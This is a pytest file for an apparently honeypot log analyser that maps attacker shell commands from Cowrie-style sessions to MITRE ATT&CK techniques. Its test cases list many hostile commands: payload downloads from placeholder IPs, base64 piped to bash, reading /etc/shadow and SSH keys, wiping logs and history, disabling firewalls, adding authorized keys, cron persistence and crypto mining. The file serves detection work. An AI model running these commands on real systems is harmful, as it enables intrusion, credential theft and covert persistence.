"""ATT&CK mapping (docs/SPEC.md §11 M5): rules, evidence, data file, report."""

from __future__ import annotations

import importlib.util
import json
import time
from pathlib import Path

import pytest
from typer.testing import CliRunner

from mirage.analysis import attack
from mirage.analysis.attack import RULES, load_data, map_session, parse_simple
from mirage.analysis.features import Session, build_sessions, read_events, split_pipeline
from mirage.analysis.report import dumps, list_rows, render_list, render_text, to_dict
from mirage.cli import app
from mirage.config import AnalysisConfig
from tests.test_analysis import bot_events, ev, line, session_of, write_log

ROOT = Path(__file__).resolve().parents[1]
COWRIE_SAMPLE = ROOT / "tests" / "data" / "cowrie_sample.json"
CYBERLAB_SAMPLE = ROOT / "tests" / "data" / "cyberlab_sample.json"


def rules_of(text: str) -> set[str]:
    """The rules a whole input line is evidence for (as map_session reads it)."""
    found, _ = attack._line_rules(text, None, 10_000)
    return {rule for rule, _, _ in found if rule}


# --- the data file -------------------------------------------------------------------------


def _import_script():
    spec = importlib.util.spec_from_file_location(
        "import_attack", ROOT / "scripts" / "import_attack.py"
    )
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_data_file_is_the_pinned_attack_release():
    script = _import_script()
    raw = json.loads(attack.DATA_FILE.read_text(encoding="utf-8"))
    assert raw["source"]["version"] == script.VERSION == "20.1"
    assert raw["source"]["sha256"] == script.SHA256
    assert raw["notice"] == script.NOTICE and "MITRE" in raw["notice"]
    assert attack.DATA_FILE.name == f"attack_v{script.VERSION}.json"


def test_every_rule_names_a_known_technique_and_its_own_tactics():
    data = load_data()
    assert sorted(data.techniques) == attack.technique_ids()
    for rule in RULES.values():
        _, tactics = data.techniques[rule.technique]
        assert rule.tactics and set(rule.tactics) <= set(tactics), rule
        assert all(t in attack.TACTIC_LABELS for t in rule.tactics)


def test_the_readme_carries_the_mitre_notice():
    readme = (ROOT / "README.md").read_text(encoding="utf-8")
    assert (
        load_data() and json.loads(attack.DATA_FILE.read_text(encoding="utf-8"))["notice"] in readme
    )


# --- command rules: what is evidence ------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("uname -a; nproc; cat /proc/cpuinfo | grep name | head -n 1", {"A01"}),
        ("cat /etc/*release", {"A01"}),
        ("whoami", {"A02"}),
        ("ps aux | grep '[Mm]iner'", {"A03"}),
        ("ip a", {"A04"}),
        ("wget google.com", {"A05"}),
        ("curl -s ifconfig.me", {"A05"}),
        ("netstat -plnt", {"A06"}),
        ("LC_ALL=C cat /etc/passwd", {"A07"}),
        ("cat /etc/group", {"A08"}),
        ("arp -a", {"A09"}),
        ("ls -la /tmp", {"A10"}),
        ("nmap -p 22 10.0.0.0/24", {"A11"}),
        ("systemctl status nginx", {"A12"}),
        ("sudo cat /etc/shadow", {"A13"}),
        ("cat /var/www/html/.env", {"A14"}),
        ("grep -ri password /var/www", {"A14"}),
        ("cat ~/.bash_history", {"A15"}),
        ("cat /root/.ssh/id_rsa", {"A16"}),
        ("echo dW5hbWUK | base64 -d | bash", {"A22", "A19"}),
        ("bash -c 'id'", {"A19", "A02"}),
        ("cd /tmp; wget -q http://203.0.113.50/x.sh -O x86.sh", {"A20"}),
        ("curl -sSo a http://203.0.113.50/a", {"A20"}),
        ("tftp -g -r mips 203.0.113.5", {"A20"}),
        ("scp -t /tmp/knrm", {"A20"}),
        (r"echo -ne '\x7f\x45\x4c\x46\x01' > .d", {"A20"}),
        ("history -c", {"A23"}),
        ("cat /dev/null>~/.bash_history", {"A23"}),
        ("unset HISTFILE", {"A24"}),
        ("export HISTFILE=/dev/null", {"A24"}),
        ("set +o history", {"A24"}),
        ("rm -rf /var/log/wtmp", {"A25"}),
        ("echo > /var/log/auth.log", {"A25"}),
        ("iptables -F", {"A26"}),
        ("ufw disable", {"A26"}),
        ("systemctl stop firewalld", {"A26"}),
        ("setenforce 0", {"A27"}),
        ("service apparmor stop", {"A27"}),
        ("chmod +x .x", {"A28"}),
        ("chattr -i -a /etc/shadow", {"A28"}),
        ("echo ssh-rsa AAAA x>>~/.ssh/authorized_keys", {"A29"}),
        ("mv .ssh/.auth_k .ssh/authorized_keys", {"A29"}),
        ("(crontab -l; echo '* * * * * /tmp/x') | crontab -", {"A30"}),
        ("echo '* * * * * root /tmp/x' > /etc/cron.d/x", {"A30"}),
        ("echo -e 'p\\nNEW\\nNEW' | passwd | bash", {"A31", "A19"}),
        ("useradd -m backup2", {"A32"}),
        ("cp x.service /etc/systemd/system/x.service", {"A33"}),
        ("echo /tmp/x >> /etc/rc.local", {"A34"}),
        ("echo /tmp/x >> ~/.bashrc", {"A35"}),
        ("./xmrig -o stratum+tcp://pool.example:3333", {"A36"}),
        ("reboot", {"A37"}),
        ("/bin/busybox wget http://203.0.113.5/m -O m", {"A20"}),
        ("sudo -u root cat /etc/shadow", {"A13"}),
        ("curl -D headers.txt http://203.0.113.5/x", {"A20"}),  # -D takes a file, not a host
        ("curl --cacert ca.pem -o a https://203.0.113.5/a", {"A20"}),
        ("timeout 10 wget http://203.0.113.5/m", {"A20"}),
        ("cat /etc/*release", {"A01"}),
        ("rm -rf /var/log/*", {"A25"}),
        ("tee /var/log/auth.log < /dev/null", {"A25"}),
        ("nohup ./kworker -o stratum+tcp://pool.example:3333 &", {"A36"}),
        ("cp x.service /root/.config/systemd/user/x.service", {"A33"}),
    ],
)
def test_rule_finds_its_evidence(text, expected):
    assert rules_of(text) == expected


@pytest.mark.parametrize(
    "text",
    [
        "echo test > a.txt; cat a.txt",
        "cd /tmp",
        "crontab -l",
        "cat ~/.ssh/authorized_keys",
        "grep ssh-rsa ~/.ssh/authorized_keys",
        "rm -rf *",  # removes, installs nothing; relative to an unknown directory
        "rm -rf /etc/rc.local ~/.bashrc",
        "cat /etc/rc.local",
        "iptables -L -n",
        "systemctl stop nginx",
        "history",
        "grep password config.php",  # not a credential file name, not a recursive hunt
        "cat config.php",
        "echo $HISTFILE",
        "python3 -c 'print(1)'",
        "sh",  # an interactive shell, nothing run in it yet
        "cat /var/log/syslog",  # reading a log clears nothing
        "base64 a.txt",
        "cat /etc/*",  # a whole directory: no file in particular
        "echo x > /etc/*",
        "unset HISTSIZE HISTFILESIZE",  # no limit: history is kept
        "echo hi >> /var/log/app.log",  # appending clears nothing
        "echo x >> ~/.bash_history",
        "date | tee -a /var/log/x.log",
        "pkill -f stratum+tcp://",  # killing a rival miner
        "grep -r stratum+tcp:// /tmp",
        "shutdown -c",  # cancels a shutdown
        "iptables -N mychain",
        "iptables -Z",
    ],
)
def test_no_evidence_no_technique(text):
    assert rules_of(text) == set()


def test_option_values_are_not_urls():
    # x86.sh looks like a host name (.sh is a TLD): it is wget's output file
    assert rules_of("wget http://203.0.113.50/b -O x86.sh") == {"A20"}
    assert rules_of("wget -qO- ifconfig.me") == {"A05"}


def test_redirections_are_parsed_without_spaces():
    simple = parse_simple("cat /dev/null>~/.bash_history 2>&1")
    assert simple.program == "cat" and simple.args == ["/dev/null"]
    assert simple.redirects == [(">", "~/.bash_history"), (">&", "1")]


def test_split_keeps_redirections_and_knows_pipes():
    assert split_pipeline("uname -a 2>&1 | grep x & id") == [
        ("uname -a 2>&1", None),
        ("grep x", "|"),
        ("id", "&"),
    ]


def test_a_cd_in_sh_c_stays_in_its_subshell():
    session = session_of([
        ev("cowrie.session.connect", 0),
        *line(1, 0, "sh -c 'cd /var/log'", 5),
        *line(2, 0, "rm wtmp", 5),
    ])  # fmt: skip
    assert [m.technique for m in map_session(session)] == ["T1059.004"]
    assert rules_of("sh -c 'cd /var/log; rm wtmp'") == {"A19", "A25"}


def test_a_bare_cd_goes_home():
    assert rules_of("cd /tmp; cd; rm -f .bash_history") == {"A23"}
    assert rules_of("cd /var/log; cd -; rm -f wtmp") == set()


def test_a_cd_gives_relative_paths_their_directory():
    session = session_of([
        ev("cowrie.session.connect", 0),
        *line(1, 0, "cd /var/log; rm -rf wtmp lastlog", 5),
    ])  # fmt: skip
    (match,) = map_session(session)
    assert match.technique == "T1685.006" and match.rules == ["A25"]


# --- session evidence ---------------------------------------------------------------------


def _logins(failed: int, success: bool = False) -> list[dict]:
    events = [ev("cowrie.session.connect", 0)]
    for i in range(failed):
        events.append(ev("cowrie.login.failed", 1 + i, username="root", password=f"pw{i}"))
    if success:
        events.append(ev("cowrie.login.success", 10, username="root", password="123456"))
    return events


def test_password_guessing_needs_repeated_failures():
    assert map_session(session_of(_logins(2))) == []
    (match,) = map_session(session_of(_logins(3)))
    assert match.technique == "T1110.001" and match.tactics == ("credential-access",)
    assert "3 failed password logins" in match.evidence[0].text
    cfg = AnalysisConfig(attack_guessing_min_failures=5)
    assert map_session(session_of(_logins(3)), cfg) == []


def test_a_password_login_is_initial_access():
    (match,) = map_session(session_of(_logins(0, success=True)))
    assert (match.technique, match.tactics) == ("T1078.003", ("initial-access",))
    assert match.evidence[0].text == "root / 123456 accepted"


def test_logged_downloads_of_ip_echo_checks_are_not_tool_transfers():
    # the engine logs every curl/wget URL as a download
    session = session_of([
        ev("cowrie.session.connect", 0),
        *line(1, 0, "curl -s ifconfig.me; wget http://203.0.113.9/", 5),
        ev("cowrie.session.file_download", 1.1, url="ifconfig.me", outfile="-"),
        ev("cowrie.session.file_download", 1.2, url="http://203.0.113.9/", outfile="index.html"),
    ])  # fmt: skip
    assert [m.technique for m in map_session(session)] == ["T1016.001"]


def test_a_command_and_its_download_event_count_once():
    url = "http://203.0.113.50/" + "a" * 400  # past the evidence text cut
    for text, logged in [
        (f"wget {url}", url),
        ("tftp -g -r mips 203.0.113.5", "tftp://203.0.113.5/mips"),
    ]:
        session = session_of([
            ev("cowrie.session.connect", 0),
            *line(1, 0, text, 5),
            ev("cowrie.session.file_download", 1.1, url=logged, outfile="/tmp/x"),
        ])  # fmt: skip
        (match,) = map_session(session)
        assert (match.technique, match.count) == ("T1105", 1), text


def test_forwarding_downloads_and_scp_uploads():
    session = Session(
        "x",
        forwards=["203.0.113.80:25"],
        downloads=[("http://203.0.113.50/a.sh", "/tmp/a.sh")],
        transfers=[("scp", "scp -t /tmp/b"), ("sftp", "sftp")],
    )
    found = {m.technique: m for m in map_session(session)}
    assert set(found) == {"T1572", "T1105"}
    assert [e.source for e in found["T1105"].evidence] == ["download", "transfer"]


def test_a_download_already_seen_in_a_command_counts_once():
    session = session_of(bot_events())  # wget line + its file_download event
    (match,) = [m for m in map_session(session) if m.technique == "T1105"]
    assert match.count == 1 and match.evidence[0].source == "command"


def test_decoded_payloads_are_read_too():
    session = Session(
        "x", decoded=[("base64", "cd /tmp\nwget http://203.0.113.9/p\nhistory -c", "00")]
    )
    found = {m.technique: m for m in map_session(session)}
    assert {"T1105", "T1070.003"} <= set(found)
    assert found["T1105"].evidence[0].source == "decoded"


def test_evidence_is_bounded_and_counted():
    session = session_of([ev("cowrie.session.connect", 0)] + [
        e for i in range(20) for e in line(1 + i, 0, f"uname -{'a' * (i + 1)}", 5)
    ])  # fmt: skip
    (match,) = map_session(session)
    assert match.count == 20 and len(match.evidence) == attack.MAX_EVIDENCE


def test_techniques_in_order_of_first_evidence():
    session = session_of([
        *_logins(0, success=True),
        *line(20, 0, "history -c", 5),
        *line(30, 0, "uname -a", 5),
    ])  # fmt: skip
    assert [m.technique for m in map_session(session)] == ["T1078.003", "T1070.003", "T1082"]


def test_disabled_mapping():
    cfg = AnalysisConfig(attack=False)
    session = session_of(bot_events())
    assert map_session(session, cfg) == []
    assert "ATT&CK: off" in render_text(session, cfg)
    assert to_dict(session, cfg)["attack"] == {"enabled": False}


@pytest.mark.parametrize(
    "make",
    [
        # many simple commands per line, nested sh -c
        lambda i: "; ".join(f"sh -c 'cat /etc/x{i}{j} >> /tmp/y{j}'" for j in range(200)),
        # long paths
        lambda i: f"cat /etc/{i}" + "/a" * 1020,
        # long attacker globs (fnmatch compiles them)
        lambda i: f"cat /etc/{i}" + "*?[a]" * 400,
        lambda i: f"echo x > /etc/cron.d/{i}" + "*" * 2000,
    ],
)
def test_hostile_lines_stay_fast(make):
    # distinct lines (no cache hit) in one session
    session = Session("x", commands=session_of(
        [ev("cowrie.session.connect", 0)]
        + [ev("cowrie.command.input", 1 + i, input=make(i)) for i in range(2000)]
    ).commands)  # fmt: skip
    # CPU time of this process, not the wall clock: other test workers (pytest -n auto)
    # cannot make it fail; quadratic or backtracking work still does (docs/SPEC.md §11 M5)
    start = time.process_time()
    map_session(session)
    assert time.process_time() - start < 2


def test_long_commands_keep_their_redirection_and_url():
    key = "ssh-rsa " + "A" * 700 + " x@y"
    assert rules_of(f'echo "{key}">>~/.ssh/authorized_keys') == {"A29"}
    assert rules_of(f"echo {key} >> .ssh/authorized_keys; chmod 600 .ssh/authorized_keys") == {
        "A29",
        "A28",
    }
    assert rules_of("wget http://203.0.113.5/" + "c" * 900) == {"A20"}


def test_sh_c_is_read_one_level_deep():
    assert rules_of("sh -c 'cd /tmp; wget http://203.0.113.9/p; chmod +x p'") == {
        "A19",
        "A20",
        "A28",
    }
    assert rules_of("""sh -c "sh -c 'history -c'\"""") == {"A19"}  # not two levels


# --- logs and reports ----------------------------------------------------------------------


def test_cowrie_and_cyberlab_logs_are_mapped():
    cowrie = build_sessions(read_events(COWRIE_SAMPLE))
    bot = {m.technique for m in map_session(cowrie["a1b2c3d4e5f6"])}
    assert bot == {"T1078.003", "T1105", "T1222.002"}
    assert {m.technique for m in map_session(cowrie["5e6f7a8b9c0d"])} == {"T1110.001"}
    cyberlab = build_sessions(read_events(CYBERLAB_SAMPLE))
    assert {m.technique for m in map_session(cyberlab["c0ffee000001"])} == {"T1078.003", "T1082"}


def test_report_text_json_and_list():
    session = session_of(bot_events())
    text = render_text(session)
    assert "ATT&CK (Enterprise v20.1" in text
    assert "T1105      Ingress Tool Transfer" in text and "Command and Control" in text
    data = json.loads(dumps(to_dict(session)))["attack"]
    assert data["version"] == "20.1" and data["source_sha256"] == load_data().sha256
    t1105 = next(t for t in data["techniques"] if t["id"] == "T1105")
    assert t1105["tactics"] == ["Command and Control"] and t1105["rules"][0]["id"] == "A20"
    assert "wget" in t1105["evidence"][0]["text"]
    rows = list_rows([session])
    assert rows[0]["tactics"] == ["INI", "DEF", "DIS", "C2"]  # kill chain order
    listed = render_list(rows)
    assert "tactics (ATT&CK)" in listed and "C2 Command and Control" in listed


def test_attacker_text_in_evidence_is_escaped():
    session = session_of(
        [ev("cowrie.session.connect", 0), *line(1, 0, "uname -a #\x1b[2J\x1b]0;x\x07", 5)]
    )
    text = render_text(session)
    assert "\x1b" not in text and "\x07" not in text and "\\x1b[2J" in text
    assert "\x1b" not in dumps(to_dict(session))


def test_cli_list_shows_tactics(tmp_path):
    log = write_log(tmp_path / "m.json", bot_events())
    result = CliRunner().invoke(
        app, ["report", "--list", "--log", str(log), "--config", "missing.yaml"]
    )
    assert result.exit_code == 0 and "C2" in result.output and "tactics:" in result.output


NETWORK = {"socket", "ssl", "http", "httpx", "httpx2", "asyncssh", "requests", "ftplib", "smtplib"}


def test_analysis_imports_no_network_module():
    """analysis/ is offline (docs/SPEC.md section 11 M5): its own imports name no network
    module (urllib.parse is a parser and allowed) and nothing of ssh/, llm/ or engine/."""
    import ast

    for path in sorted((ROOT / "src" / "mirage" / "analysis").glob("*.py")):
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
            if isinstance(node, ast.Import):
                names = [alias.name for alias in node.names]
            elif isinstance(node, ast.ImportFrom):
                names = [node.module or ""]
            else:
                continue
            for name in names:
                assert name.split(".")[0] not in NETWORK, (path.name, name)
                assert name != "urllib.request", (path.name, name)
                assert not name.startswith(("mirage.ssh", "mirage.llm", "mirage.engine")), (
                    path.name,
                    name,
                )
